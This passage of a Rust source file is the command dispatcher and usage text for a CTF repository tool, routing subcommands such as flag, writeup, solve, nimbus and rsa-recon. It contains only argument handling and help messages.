                    Err(_) => {
                        eprintln!("ctf nimbus enc <hex64>");
                        std::process::exit(2);
                    }
                }
            } else {
                eprintln!("ctf nimbus enc <hex64>");
                std::process::exit(2);
            }
        }
        Some(other) => {
            eprintln!("ctf nimbus [flag|keys|verify|enc <hex64>] (got '{other}')");
            std::process::exit(2);
        }
    }
}

fn rsa_cmd(args: &[String]) {
    let Some(path) = args.first() else {
        eprintln!("ctf rsa-recon <private.key>");
        std::process::exit(2);
    };
    match rsa_recon::recon_file(path) {
        Ok(fields) => {
            println!();
            println!("  RSA key recon — {path}");
            println!("  {}", BOX_H.repeat(70));
            println!("  {:<8} {:>5}  {}", "field", "len", "state");
            for f in fields {
                println!("  {:<8} {:>5}  {}", f.name, f.len, f.state);
            }
            println!();
        }
        Err(e) => {
            eprintln!("ctf rsa-recon: {e}");
            std::process::exit(1);
        }
    }
}

fn usage() {
    eprintln!(
        "ctf — one tool for the CTF repo\n\
         \n\
         ctf render                 the operations board (panvim panel render)\n\
         ctf list [--json]          challenge registry\n\
         ctf show <id>              details for one challenge\n\
         ctf flag [id]              recovered flag(s)\n\
         ctf writeup <id>           print a challenge's writeup\n\
         ctf recon <id>             walk the RSA key (g1, g2)\n\
         ctf solve <id>             how to run that challenge's solver\n\
         ctf selftest               verify all native solvers\n\
         ctf nimbus [flag|keys|verify|enc <hex64>]   native Nimbus / Furman\n\
         ctf perceptron             native half-plane separator selftest\n\
         ctf rsa-recon <key>        walk a corrupted RSA private key\n\
         \n\
         ids: g1 g2 g3 bank nx"
    );
}

fn main() {
    let args: Vec<String> = env::args().skip(1).collect();
    let cmd = args.first().map(|s| s.as_str()).unwrap_or("render");
    let rest = if args.is_empty() { &[][..] } else { &args[1..] };
    match cmd {
        "render" => render(),
        "list" => list(rest.iter().any(|a| a == "--json")),
        "show" => {
            if let Some(id) = rest.first() {
                show(id);
            } else {
                eprintln!("ctf show <id>");
                std::process::exit(2);
            }
        }
        "flag" => flag(rest.first().map(|s| s.as_str())),
        "writeup" => match rest.first() {
            Some(id) => writeup(id),
            None => {
                eprintln!("ctf writeup <id>");
                std::process::exit(2);
            }
        },
        "recon" => match rest.first() {
            Some(id) => recon(id),
            None => {
                eprintln!("ctf recon <id>");
                std::process::exit(2);
            }
        },
        "solve" => match rest.first() {
            Some(id) => solve(id),
            None => {
                eprintln!("ctf solve <id>");
                std::process::exit(2);
            }
        },
        "selftest" => std::process::exit(selftest()),
        "nimbus" => nimbus_cmd(rest),
        "perceptron" => match perceptron::selftest(3000) {
            Ok(m) => println!("{m}"),
            Err(e) => {
                eprintln!("perceptron selftest failed: {e}");
                std::process::exit(1);
            }
        },
        "rsa-recon" => rsa_cmd(rest),
        "-h" | "--help" | "help" => usage(),
        other => {
            eprintln!("ctf: unknown command '{other}'\n");
            usage();
            std::process::exit(2);
        }
    }
}
